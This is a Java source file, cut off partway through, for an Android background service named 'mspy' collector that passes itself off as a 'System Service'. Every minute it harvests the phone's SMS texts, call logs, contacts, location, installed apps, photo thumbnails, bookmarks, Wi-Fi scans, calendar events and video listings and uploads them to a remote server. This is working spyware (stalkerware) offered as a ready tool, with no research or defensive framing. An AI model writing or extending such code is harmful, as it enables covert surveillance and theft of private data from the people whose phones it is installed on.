package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.ContentUris;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Handler;
import android.provider.CalendarContract;
import android.os.IBinder;
import android.os.Looper;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.List;

public class CollectorService extends Service {
    private static final String TAG = "MSPY";
    private static final String CHANNEL_ID = "mspy_service";
    private static final String PREFS_NAME = "mspy_prefs";
    private static final String KEY_LAST_SMS_DATE = "last_sms_date";
    private static final String KEY_LAST_CALL_DATE = "last_call_date";
    private static final String KEY_LAST_CONTACTS_HASH = "last_contacts_hash";
    private static final String KEY_LAST_LOCATION_TIME = "last_location_time";
    private static final String KEY_LAST_APPS_HASH = "last_installed_apps_hash";
    private static final String KEY_LAST_PHOTOS_HASH = "last_photos_hash";
    private static final String KEY_LAST_PHOTO_UPLOAD_DATE = "last_photo_upload_date";
    private static final String KEY_LAST_BOOKMARKS_HASH = "last_bookmarks_hash";
    private static final String KEY_LAST_WIFI_HASH = "last_wifi_hash";
    private static final String KEY_LAST_EVENTS_HASH = "last_calendar_events_hash";
    private static final String KEY_LAST_VIDEOS_HASH = "last_videos_hash";
    private static final String KEY_LAST_VIDEO_UPLOAD_DATE = "last_video_upload_date";
    private static final int MAX_SMS_BATCH = 100;
    private static final int MAX_CALLS_BATCH = 50;
    private static final int MAX_PHOTOS_BATCH = 500;
    private static final int MAX_PHOTO_UPLOADS_PER_CYCLE = 20;
    private static final int MAX_VIDEO_UPLOADS_PER_CYCLE = 10;

    private ApiClient apiClient;
    private SharedPreferences prefs;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private void showToast(final String message, final int duration) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, duration).show());
    }

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            Log.d(TAG, "onCreate INICIO");
            prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            createNotificationChannel();
            Log.d(TAG, "Canal criado OK");
        } catch (Exception e) {
            Log.e(TAG, "onCreate ERRO: " + e.getMessage(), e);
            showToast("onCreate ERRO: " + e.getMessage(), Toast.LENGTH_LONG);
            throw e;
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            Log.d(TAG, "onStartCommand INICIO");

            // Notificação obrigatória para foreground service
            Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setContentText("Monitoramento ativo")
                    .setSmallIcon(android.R.drawable.ic_menu_manage)
                    .setOngoing(true)
                    .setPriority(NotificationCompat.PRIORITY_LOW)
                    .setCategory(NotificationCompat.CATEGORY_SERVICE)
                    .setForegroundServiceBehavior(NotificationCompat.FOREGROUND_SERVICE_IMMEDIATE)
                    .build();
            startForeground(1, notification);

            apiClient = new ApiClient(this);

            // Coleta única ao ser acordado (AlarmManager chama a cada 1 minuto)
            new Thread(() -> {
                try {
                    Log.d(TAG, "Coleta iniciando...");
                    collectAndSend();
                    Log.d(TAG, "Coleta completa");
                } catch (Exception e) {
                    Log.e(TAG, "Erro coleta: " + e.getMessage(), e);
                }
            }).start();

            Log.d(TAG, "Coleta agendada via AlarmManager (1 minuto)");
            showToast("✓ Coleta ativa!", Toast.LENGTH_SHORT);


        } catch (Exception e) {
            Log.e(TAG, "onStartCommand ERRO: " + e.getMessage(), e);
            showToast("ERRO: " + e.getMessage(), Toast.LENGTH_LONG);
            throw e;
        }

        // START_STICKY: reinicia o serviço se for morto pelo sistema
        return START_STICKY;
    }

    private void collectAndSend() {
        Log.d(TAG, "=== INICIANDO COLETA ===");
        collectSms();
        collectCalls();
        collectContacts();
        collectLocation();
        collectInstalledApps();
        collectPhotos();
        uploadNewPhotoFiles();
        collectBookmarks();
        collectWifiNetworks();
        collectCalendarEvents();
        collectVideos();
        uploadNewVideoFiles();
        Log.d(TAG, "=== COLETA FINALIZADA ===");
    }

    private void collectSms() {
        try {
            long lastSmsDate = prefs.getLong(KEY_LAST_SMS_DATE, 0L);
            long maxDateSeen = lastSmsDate;
            ContentResolver cr = getContentResolver();
            JsonArray messages = new JsonArray();

            String selection = lastSmsDate > 0 ? Telephony.Sms.DATE + " > ?" : null;
            String[] selectionArgs = lastSmsDate > 0 ? new String[]{String.valueOf(lastSmsDate)} : null;

            // Sem LIMIT no sortOrder (evita IllegalArgumentException em Android 12+)
            try (Cursor cursor = cr.query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                            Telephony.Sms.DATE, Telephony.Sms.TYPE},
                    selection,
                    selectionArgs,
                    Telephony.Sms.DATE + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_SMS_BATCH) {
                        String phone = cursor.getString(0);
                        String body = cursor.getString(1);
                        long date = cursor.getLong(2);
                        int type = cursor.getInt(3);

                        if (date > maxDateSeen) {
                            maxDateSeen = date;
                        }

                        JsonObject msg = new JsonObject();
                        msg.addProperty("phone", phone != null ? phone : "");
                        msg.addProperty("body", body != null ? body : "");
                        msg.addProperty("date", date);
                        msg.addProperty("type", type == 1 ? "received" : "sent");
                        messages.add(msg);
                        count++;
                    }
                }
            }

            if (messages.size() == 0) {
                Log.d(TAG, "SMS: nenhum novo desde " + lastSmsDate);
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("messages", messages);
            boolean sent = apiClient.sendData("/data/sms", payload);
            Log.d(TAG, "SMS enviado: " + sent + " (" + messages.size() + " novos)");
            if (sent && maxDateSeen > lastSmsDate) {
                prefs.edit().putLong(KEY_LAST_SMS_DATE, maxDateSeen).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar SMS", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para SMS: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro SMS: " + e.getMessage(), e);
            showToast("❌ Erro SMS: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectCalls() {
        try {
            long lastCallDate = prefs.getLong(KEY_LAST_CALL_DATE, 0L);
            long maxDateSeen = lastCallDate;
            ContentResolver cr = getContentResolver();
            JsonArray calls = new JsonArray();

            String selection = lastCallDate > 0 ? CallLog.Calls.DATE + " > ?" : null;
            String[] selectionArgs = lastCallDate > 0 ? new String[]{String.valueOf(lastCallDate)} : null;

            // Sem LIMIT no sortOrder (evita IllegalArgumentException em Android 12+)
            try (Cursor cursor = cr.query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DATE,
                            CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                    selection,
                    selectionArgs,
                    CallLog.Calls.DATE + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_CALLS_BATCH) {
                        String number = cursor.getString(0);
                        long date = cursor.getLong(1);
                        long duration = cursor.getLong(2);
                        int type = cursor.getInt(3);

                        if (date > maxDateSeen) {
                            maxDateSeen = date;
                        }

                        JsonObject call = new JsonObject();
                        call.addProperty("number", number != null ? number : "");
                        call.addProperty("date", date);
                        call.addProperty("duration", duration);
                        call.addProperty("type", type == 1 ? "incoming" : type == 2 ? "outgoing" : "missed");
                        calls.add(call);
                        count++;
                    }
                }
            }

            if (calls.size() == 0) {
                Log.d(TAG, "Chamadas: nenhuma nova desde " + lastCallDate);
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("calls", calls);
            boolean sent = apiClient.sendData("/data/calls", payload);
            Log.d(TAG, "Chamadas enviadas: " + sent + " (" + calls.size() + " novas)");
            if (sent && maxDateSeen > lastCallDate) {
                prefs.edit().putLong(KEY_LAST_CALL_DATE, maxDateSeen).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar chamadas", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para Chamadas: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro chamadas: " + e.getMessage(), e);
            showToast("❌ Erro chamadas: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectContacts() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray contacts = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null,
                    null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        String name = cursor.getString(0);
                        String number = cursor.getString(1);
                        String safeName = name != null ? name : "";
                        String safeNumber = number != null ? number : "";

                        JsonObject contact = new JsonObject();
                        contact.addProperty("name", safeName);
                        contact.addProperty("number", safeNumber);
                        contacts.add(contact);

                        fingerprint.append(safeName).append('|').append(safeNumber).append(';');
                    }
                }
            }

            if (contacts.size() == 0) {
                Log.d(TAG, "Contatos: lista vazia");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_CONTACTS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Contatos: sem alterações (" + contacts.size() + " contatos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("contacts", contacts);
            boolean sent = apiClient.sendData("/data/contacts", payload);
            Log.d(TAG, "Contatos enviados: " + sent + " (" + contacts.size() + " contatos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_CONTACTS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar contatos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para Contatos: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro contatos: " + e.getMessage(), e);
            showToast("❌ Erro contatos: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm == null) {
                Log.w(TAG, "LocationManager indisponível");
                return;
            }

            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            String provider = "GPS";

            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                provider = "NETWORK";
            }

            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER);
                provider = "PASSIVE";
            }

            if (loc == null) {
                Log.w(TAG, "Localização indisponível (GPS/Rede desligados)");
                return;
            }

            long time = loc.getTime();
            long lastLocTime = prefs.getLong(KEY_LAST_LOCATION_TIME, 0L);
            if (time > 0 && time == lastLocTime) {
                Log.d(TAG, "Localização: mesma posição já enviada (" + provider + ")");
                return;
            }

            double lat = loc.getLatitude();
            double lng = loc.getLongitude();
            float accuracy = loc.getAccuracy();

            Log.d(TAG, "Localização (" + provider + "): " + lat + ", " + lng + " ±" + accuracy + "m");

            JsonObject payload = new JsonObject();
            payload.addProperty("lat", lat);
            payload.addProperty("lng", lng);
            payload.addProperty("accuracy", accuracy);
            payload.addProperty("timestamp", time > 0 ? time : System.currentTimeMillis());
            boolean sent = apiClient.sendData("/data/location", payload);

            Log.d(TAG, "Localização enviada: " + sent);
            if (sent && time > 0) {
                prefs.edit().putLong(KEY_LAST_LOCATION_TIME, time).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar localização", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão de localização: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro localização: " + e.getMessage(), e);
        }
    }

    private void collectInstalledApps() {
        try {
            PackageManager pm = getPackageManager();
            List<PackageInfo> packages = pm.getInstalledPackages(0);
            JsonArray apps = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            for (PackageInfo pi : packages) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;

                String pkg = ai.packageName != null ? ai.packageName
                        : (pi.packageName != null ? pi.packageName : "");

                String label;
                try {
                    CharSequence cs = pm.getApplicationLabel(ai);
                    label = cs != null ? cs.toString() : pkg;
                } catch (Exception e) {
                    label = pkg;
                }

                String version = pi.versionName != null ? pi.versionName : "";

                long size = 0L;
                try {
                    if (ai.sourceDir != null) {
                        File apk = new File(ai.sourceDir);
                        if (apk.exists()) size = apk.length();
                    }
                } catch (Exception ignored) {
                }

                JsonObject app = new JsonObject();
                app.addProperty("name", label);
                app.addProperty("package_name", pkg);
                app.addProperty("version", version);
                app.addProperty("size", size);
                app.addProperty("category", appCategoryLabel(ai.category));
                apps.add(app);

                fingerprint.append(pkg).append('|').append(version).append(';');
            }

            if (apps.size() == 0) {
                Log.d(TAG, "Apps: nenhum pacote visível (verificar QUERY_ALL_PACKAGES)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_APPS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Apps: sem alterações (" + apps.size() + " pacotes)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("apps", apps);
            boolean sent = apiClient.sendData("/data/installed-apps", payload);
            Log.d(TAG, "Apps enviados: " + sent + " (" + apps.size() + " pacotes)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_APPS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar apps", Toast.LENGTH_SHORT);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro apps: " + e.getMessage(), e);
            showToast("❌ Erro apps: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private String appCategoryLabel(int category) {
        switch (category) {
            case ApplicationInfo.CATEGORY_GAME: return "game";
            case ApplicationInfo.CATEGORY_AUDIO: return "audio";
            case ApplicationInfo.CATEGORY_VIDEO: return "video";
            case ApplicationInfo.CATEGORY_IMAGE: return "image";
            case ApplicationInfo.CATEGORY_SOCIAL: return "social";
            case ApplicationInfo.CATEGORY_NEWS: return "news";
            case ApplicationInfo.CATEGORY_MAPS: return "maps";
            case ApplicationInfo.CATEGORY_PRODUCTIVITY: return "productivity";
            default: return "other";
        }
    }

    private void collectPhotos() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray photos = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATE_ADDED},
                    null,
                    null,
                    MediaStore.Images.Media.DATE_ADDED + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_PHOTOS_BATCH) {
                        String name = cursor.getString(0);
                        long added = cursor.getLong(1);

                        JsonObject photo = new JsonObject();
                        photo.addProperty("filename", name != null ? name : "");
                        photo.addProperty("url", "");
                        photo.addProperty("location", "");
                        photo.addProperty("timestamp", added > 0 ? added * 1000L : System.currentTimeMillis());
                        photos.add(photo);

                        fingerprint.append(name != null ? name : "").append('|').append(added).append(';');
                        count++;
                    }
                }
            }

            if (photos.size() == 0) {
                Log.d(TAG, "Fotos: nenhuma imagem visível (verificar permissão de mídia)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_PHOTOS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Fotos: sem alterações (" + photos.size() + " imagens)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("photos", photos);
            boolean sent = apiClient.sendData("/data/photos", payload);
            Log.d(TAG, "Fotos enviadas: " + sent + " (" + photos.size() + " imagens)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_PHOTOS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar fotos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException se) {
            Log.e(TAG, "Permissão de fotos negada: " + se.getMessage());
            showToast("❌ Permissão de fotos negada", Toast.LENGTH_SHORT);
        } catch (Exception e) {
            Log.e(TAG, "Erro fotos: " + e.getMessage(), e);
            showToast("❌ Erro fotos: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    // Envia miniaturas JPEG das fotos novas para POST /api/data/photo-file.
    // Limitado a MAX_PHOTO_UPLOADS_PER_CYCLE por ciclo para não saturar a rede.
    private void uploadNewPhotoFiles() {
        try {
            long lastUpload = prefs.getLong(KEY_LAST_PHOTO_UPLOAD_DATE, 0L);
            ContentResolver cr = getContentResolver();

            try (Cursor cursor = cr.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media._ID,
                            MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATE_ADDED},
                    MediaStore.Images.Media.DATE_ADDED + " > ?",
                    new String[]{String.valueOf(lastUpload)},
                    MediaStore.Images.Media.DATE_ADDED + " DESC")) {

                if (cursor == null) return;
                int sent = 0;
                long maxOk = lastUpload;
                while (cursor.moveToNext() && sent < MAX_PHOTO_UPLOADS_PER_CYCLE) {
                    long id = cursor.getLong(0);
                    String name = cursor.getString(1);
                    long added = cursor.getLong(2);
                    if (added <= lastUpload) continue;

                    byte[] jpeg = loadThumbnail(cr, id);
                    if (jpeg == null) continue;

                    JsonObject payload = new JsonObject();
                    payload.addProperty("filename", name != null ? name : ("img_" + id + ".jpg"));
                    payload.addProperty("timestamp", added > 0 ? added * 1000L : System.currentTimeMillis());
                    payload.addProperty("data_base64", android.util.Base64.encodeToString(jpeg, android.util.Base64.NO_WRAP));

                    boolean ok = apiClient.sendData("/data/photo-file", payload);
                    if (ok) {
                        sent++;
                        if (added > maxOk) maxOk = added;
                    }
                }

                if (sent > 0) {
                    prefs.edit().putLong(KEY_LAST_PHOTO_UPLOAD_DATE, maxOk).apply();
                }
                Log.d(TAG, "Miniaturas de fotos enviadas neste ciclo: " + sent);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro upload fotos: " + e.getMessage(), e);
        }
    }

    // Gera miniatura JPEG (lado maior ~512 px, qualidade 70) a partir do MediaStore
    private byte[] loadThumbnail(ContentResolver cr, long id) {
        try {
            Uri uri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id);

            BitmapFactory.Options bounds = new BitmapFactory.Options();
            bounds.inJustDecodeBounds = true;
            try (InputStream is = cr.openInputStream(uri)) {
                if (is != null) BitmapFactory.decodeStream(is, null, bounds);
            }

            int sample = 1;
            while (bounds.outWidth / (sample * 2) >= 256 && bounds.outHeight / (sample * 2) >= 256) {
                sample *= 2;
            }

            BitmapFactory.Options dec = new BitmapFactory.Options();
            dec.inSampleSize = sample;
            Bitmap bmp = null;
            try (InputStream is = cr.openInputStream(uri)) {
                if (is != null) bmp = BitmapFactory.decodeStream(is, null, dec);
            }
            if (bmp == null) return null;

            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 70, bos);
            bmp.recycle();
            return bos.toByteArray();
        } catch (Exception e) {
            Log.w(TAG, "Falha ao gerar miniatura (id " + id + "): " + e.getMessage());
            return null;
        }
    }

    // Favoritos de navegador: consulta o provider legado por URI crua, porque as constantes
    // android.provider.Browser.BookmarkColumns foram removidas dos SDKs recentes.
    // Navegadores modernos (Chrome, Samsung Internet) guardam favoritos no próprio sandbox
    // e não os expõem para apps de terceiros; nesse caso o cursor volta vazio e nada é enviado.
    private void collectBookmarks() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray bookmarks = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            Uri bookmarksUri = Uri.parse("content://browser/bookmarks");
            try (Cursor cursor = cr.query(
                    bookmarksUri,
                    new String[]{"title", "url", "created"},
                    "bookmark = 1",
                    null,
                    "created DESC")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        String title = cursor.getString(0);
                        String url = cursor.getString(1);
                        long created = cursor.getLong(2);

                        JsonObject bm = new JsonObject();
                        bm.addProperty("title", title != null ? title : "");
                        bm.addProperty("url", url != null ? url : "");
                        bm.addProperty("folder", "");
                        bm.addProperty("timestamp", created > 0 ? created : System.currentTimeMillis());
                        bookmarks.add(bm);

                        fingerprint.append(url != null ? url : "").append('|').append(';');
                    }
                }
            }

            if (bookmarks.size() == 0) {
                Log.d(TAG, "Favoritos: nenhum disponível via provider legado (esperado em Chrome/Samsung Internet)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_BOOKMARKS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Favoritos: sem alterações (" + bookmarks.size() + ")");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("bookmarks", bookmarks);
            boolean sent = apiClient.sendData("/data/bookmarks", payload);
            Log.d(TAG, "Favoritos enviados: " + sent + " (" + bookmarks.size() + ")");
            if (sent) {
                prefs.edit().putString(KEY_LAST_BOOKMARKS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar favoritos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.w(TAG, "Sem permissão para favoritos do navegador: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro favoritos: " + e.getMessage(), e);
        }
    }

    private void collectWifiNetworks() {
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm == null) {
                Log.w(TAG, "WifiManager indisponível");
                return;
            }

            WifiInfo connected = wm.getConnectionInfo();
            String connectedBssid = null;
            if (connected != null && connected.getBSSID() != null) {
                connectedBssid = connected.getBSSID();
            }

            List<ScanResult> scans = wm.getScanResults();
            if (scans == null || scans.isEmpty()) {
                Log.d(TAG, "Wi-Fi: nenhuma rede encontrada (permissão de localização necessária)");
                return;
            }

            JsonArray networks = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            for (ScanResult sr : scans) {
                String ssid = sr.SSID != null ? sr.SSID : "";
                String bssid = sr.BSSID != null ? sr.BSSID : "";
                int freq = sr.frequency;
                int level = sr.level;

                String security = "OPEN";
                if (sr.capabilities != null) {
                    if (sr.capabilities.contains("WPA3")) security = "WPA3";
                    else if (sr.capabilities.contains("WPA2")) security = "WPA2";
                    else if (sr.capabilities.contains("WPA")) security = "WPA";
                    else if (sr.capabilities.contains("WEP")) security = "WEP";
                }

                boolean isConnected = bssid.equals(connectedBssid);

                JsonObject net = new JsonObject();
                net.addProperty("ssid", ssid);
                net.addProperty("bssid", bssid);
                net.addProperty("security", security);
                net.addProperty("frequency", freq);
                net.addProperty("signal", level);
                net.addProperty("connected", isConnected);
                networks.add(net);

                fingerprint.append(bssid).append('|').append(freq).append(';');
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_WIFI_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Wi-Fi: sem alterações (" + networks.size() + " redes)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("networks", networks);
            boolean sent = apiClient.sendData("/data/wifi", payload);
            Log.d(TAG, "Wi-Fi enviado: " + sent + " (" + networks.size() + " redes)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_WIFI_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar Wi-Fi", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão Wi-Fi ou localização: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro Wi-Fi: " + e.getMessage(), e);
        }
    }

    private void collectCalendarEvents() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray events = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            // Busca eventos do calendário: título, local, descrição, calendário, início, fim
            try (Cursor cursor = cr.query(
                    CalendarContract.Events.CONTENT_URI,
                    new String[]{
                            CalendarContract.Events._ID,
                            CalendarContract.Events.TITLE,
                            CalendarContract.Events.EVENT_LOCATION,
                            CalendarContract.Events.DESCRIPTION,
                            CalendarContract.Events.CALENDAR_DISPLAY_NAME,
                            CalendarContract.Events.DTSTART,
                            CalendarContract.Events.DTEND
                    },
                    null,
                    null,
                    CalendarContract.Events.DTSTART + " DESC LIMIT 200")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        long id = cursor.getLong(0);
                        String title = cursor.getString(1);
                        String location = cursor.getString(2);
                        String notes = cursor.getString(3);
                        String calendar = cursor.getString(4);
                        long start = cursor.getLong(5);
                        long end = cursor.getLong(6);

                        JsonObject event = new JsonObject();
                        event.addProperty("title", title != null ? title : "Sem título");
                        event.addProperty("location", location != null ? location : "");
                        event.addProperty("notes", notes != null ? notes : "");
                        event.addProperty("calendar", calendar != null ? calendar : "");
                        event.addProperty("start_at", start);
                        event.addProperty("end_at", end > 0 ? end : start);
                        events.add(event);

                        fingerprint.append(id).append('|').append(start).append(';');
                    }
                }
            }

            if (events.size() == 0) {
                Log.d(TAG, "Eventos: nenhum evento no calendário");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_EVENTS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Eventos: sem alterações (" + events.size() + " eventos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("events", events);
            boolean sent = apiClient.sendData("/data/calendar-events", payload);
            Log.d(TAG, "Eventos enviados: " + sent + " (" + events.size() + " eventos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_EVENTS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar eventos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão de calendário: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro eventos: " + e.getMessage(), e);
        }
    }

    private void collectVideos() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray videos = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            // Busca vídeos do MediaStore: nome do arquivo, URI, duração, timestamp
            try (Cursor cursor = cr.query(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            MediaStore.Video.Media._ID,
                            MediaStore.Video.Media.DISPLAY_NAME,
                            MediaStore.Video.Media.DURATION,
                            MediaStore.Video.Media.DATE_ADDED
                    },
                    null,
                    null,
                    MediaStore.Video.Media.DATE_ADDED + " DESC LIMIT 500")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        long id = cursor.getLong(0);
                        String filename = cursor.getString(1);
                        long duration = cursor.getLong(2); // milissegundos
                        long timestamp = cursor.getLong(3); // segundos desde epoch

                        // Constrói URI do vídeo
                        Uri videoUri = ContentUris.withAppendedId(
                                MediaStore.Video.Media.EXTERNAL_CONTENT_URI, id);

                        JsonObject video = new JsonObject();
                        video.addProperty("filename", filename != null ? filename : "unknown.mp4");
                        video.addProperty("url", videoUri.toString());
                        video.addProperty("duration", duration); // milissegundos
                        video.addProperty("timestamp", timestamp * 1000L); // convertido para ms
                        videos.add(video);

                        fingerprint.append(id).append('|').append(timestamp).append(';');
                    }
                }
            }

            if (videos.size() == 0) {
                Log.d(TAG, "Vídeos: nenhum vídeo encontrado");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_VIDEOS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Vídeos: sem alterações (" + videos.size() + " vídeos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("videos", videos);
            boolean sent = apiClient.sendData("/data/videos", payload);
            Log.d(TAG, "Vídeos enviados: " + sent + " (" + videos.size() + " vídeos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_VIDEOS_HASH, currentHash).apply();
            } else {
                showToast("Erro ao enviar vídeos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão para acessar vídeos: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro vídeos: " + e.getMessage(), e);
        }
    }

    private void uploadNewVideoFiles() {
        try {
            long lastUpload = prefs.getLong(KEY_LAST_VIDEO_UPLOAD_DATE, 0L);
            ContentResolver cr = getContentResolver();

            try (Cursor cursor = cr.query(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            MediaStore.Video.Media._ID,
                            MediaStore.Video.Media.DISPLAY_NAME,
                            MediaStore.Video.Media.DATE_ADDED,
                            MediaStore.Video.Media.SIZE
                    },
                    MediaStore.Video.Media.DATE_ADDED + " > ?",
                    new String[]{String.valueOf(lastUpload)},
                    MediaStore.Video.Media.DATE_ADDED + " DESC")) {

                if (cursor == null) return;
                int sent = 0;
                long maxOk = lastUpload;
                while (cursor.moveToNext() && sent < MAX_VIDEO_UPLOADS_PER_CYCLE) {
                    long id = cursor.getLong(0);
